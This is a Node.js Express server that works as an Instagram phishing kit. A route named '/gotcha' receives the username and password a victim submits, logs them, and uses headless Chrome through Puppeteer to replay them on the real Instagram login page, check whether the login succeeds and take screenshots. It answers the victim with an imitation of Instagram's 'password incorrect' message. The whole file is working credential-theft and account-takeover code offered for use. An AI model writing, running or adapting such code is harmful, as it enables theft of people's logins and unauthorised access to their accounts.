const http = require("http")
const express = require("express")
const path = require("path")
const pup = require("puppeteer")
const ejs = require("ejs")
const app = express()

app.use(express.urlencoded({extended:true}))
app.use(express.json())
app.set("view engine","ejs")
app.set("views",path.join(__dirname,"views"))
app.use(express.static(path.join(__dirname,"public")))

app.get("/",(req,res)=>{

     res.render("entry")
})

app.get("/login",(req,res)=>{
    
      setTimeout(() => {
          res.render("index")
      },500);
      
     
})
app.post("/gotcha",async (req,res)=>{
    const data = req.body
    const username = req.body.username
    const password = req.body.password
    var browser,page
    console.log("\n\n[Incoming Submission]:",data)
    try{
     browser = await pup.launch({headless:true,executablePath: 'C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe'})
    console.log("\n Chrome Browser launched ... \n")
 

    
    page = await browser.newPage()
    await page.goto("https://www.instagram.com/",{waitUntil:"networkidle2",timeout:60000})
    console.log("instagram Page launched.. \n")
  
      const geeks = await page.$$eval("title",inps => inps.map(inp => inp.innerHTML))
       console.log("[ *Page Titles* ]: ", geeks )
     
       const inputs = await page.$$eval("input",inps => inps.map(inp => inp.name))
       console.log("\n INPUTS FIELDS FOUND :: ",inputs)
    



       const buttons = await page.$$eval("button",inps => inps.map(inp => inp.type))
       console.log("Button Types Present: ", buttons )
   

    
      await page.type("input[name='username']",username)
      console.log("\n Username typed...")
  

    
      await page.type("input[name='password']",password)
      console.log("Password typed...")
   
    
      await page.click("button[type='submit']")
      console.log("Form Submitted ...  ")
  
   
    setTimeout(async () => {
      const checker = await page.$$eval("title", tits => tits.map(tit => tit.innerHTML))
      const len = checker.length
        if(len > 3){
      console.log("\n[ 🎇🎇...LOGIN SUCCESSFUL ...🎊🎊] :")
      console.log("\n\n[* New Titles *]: ",checker)
      res.json({success:true,message:"Login Successful"})

      const anon = await page.$$eval("button", bts => bts.map(bt => bt.type))
      console.log("[* New Buttons *] :" , anon)

      await page.click("button[type='button']")
      console.log("New button clicked")
   
       setTimeout(async () => {
          await page.screenshot({path:"success.png",fullPage:true})
         console.log("Screenshot taken ...")
       }, 12000);

      
    }else{
      console.log("\n\n [🎇🎇.... LOGIN FAILED....🎇🎇]")
      res.json({success:false,message:"Sorry ,your password was incorrect .Please double-check your password "})
      await page.screenshot({path:"client.jpg",fullPage:true})
      console.log("\n\n (.. Screenshot Captured and saved ..)")
      console.log("\n([**Available Titles**]",checker)
    }
    },12000);


    } catch(err){
       console.log("Error submitting form :",err)
    }

    
})

const server = http.createServer(app)

server.listen(99,"0.0.0.0",()=>{
    console.log("running")
})